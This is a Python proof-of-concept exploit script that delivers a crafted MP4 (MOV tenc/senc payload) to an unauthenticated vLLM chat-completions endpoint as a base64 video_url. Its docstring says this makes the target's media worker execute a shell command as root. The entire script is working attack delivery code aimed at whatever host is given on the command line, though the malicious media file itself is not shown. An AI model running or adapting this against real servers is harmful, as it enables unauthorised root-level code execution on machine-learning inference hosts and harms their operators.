#!/usr/bin/env python3
"""Send the MOV tenc/senc payload to a vLLM /v1/chat/completions endpoint.

Usage: python3 send.py <target-ip-or-host> [port] [model] [mp4]

One unauthenticated HTTP request; no UDP, no second request.
The target's media worker loads the MP4 and executes `id>/tmp/pwned_s2` as root,
then the process aborts (the connection may be dropped - that is expected).
"""
import base64
import http.client
import os
import json
import sys

target = sys.argv[1]
port = int(sys.argv[2]) if len(sys.argv) > 2 else 8000
model = sys.argv[3] if len(sys.argv) > 3 else "Qwen/Qwen2.5-VL-3B-Instruct"
path = sys.argv[4] if len(sys.argv) > 4 else "drain.mp4"

data = base64.b64encode(open(path, "rb").read()).decode()
body = json.dumps({
    "model": model,
    "max_tokens": 1,
    "messages": [{
        "role": "user",
        "content": [
            {"type": "text", "text": "hi"},
            {"type": "video_url", "video_url": {"url": "data:video/mp4;base64," + data}},
        ],
    }],
}).encode()

print("POST %d bytes to http://%s:%d/v1/chat/completions" % (len(body), target, port))
c = http.client.HTTPConnection(target, port, timeout=int(os.environ.get("SEND_TIMEOUT", "120")))
try:
    c.request("POST", "/v1/chat/completions", body=body,
              headers={"Content-Type": "application/json"})
    r = c.getresponse()
    print("HTTP", r.status, r.read()[:200])
except Exception as e:  # the worker aborts after the command
    print("request ended:", type(e).__name__, e)
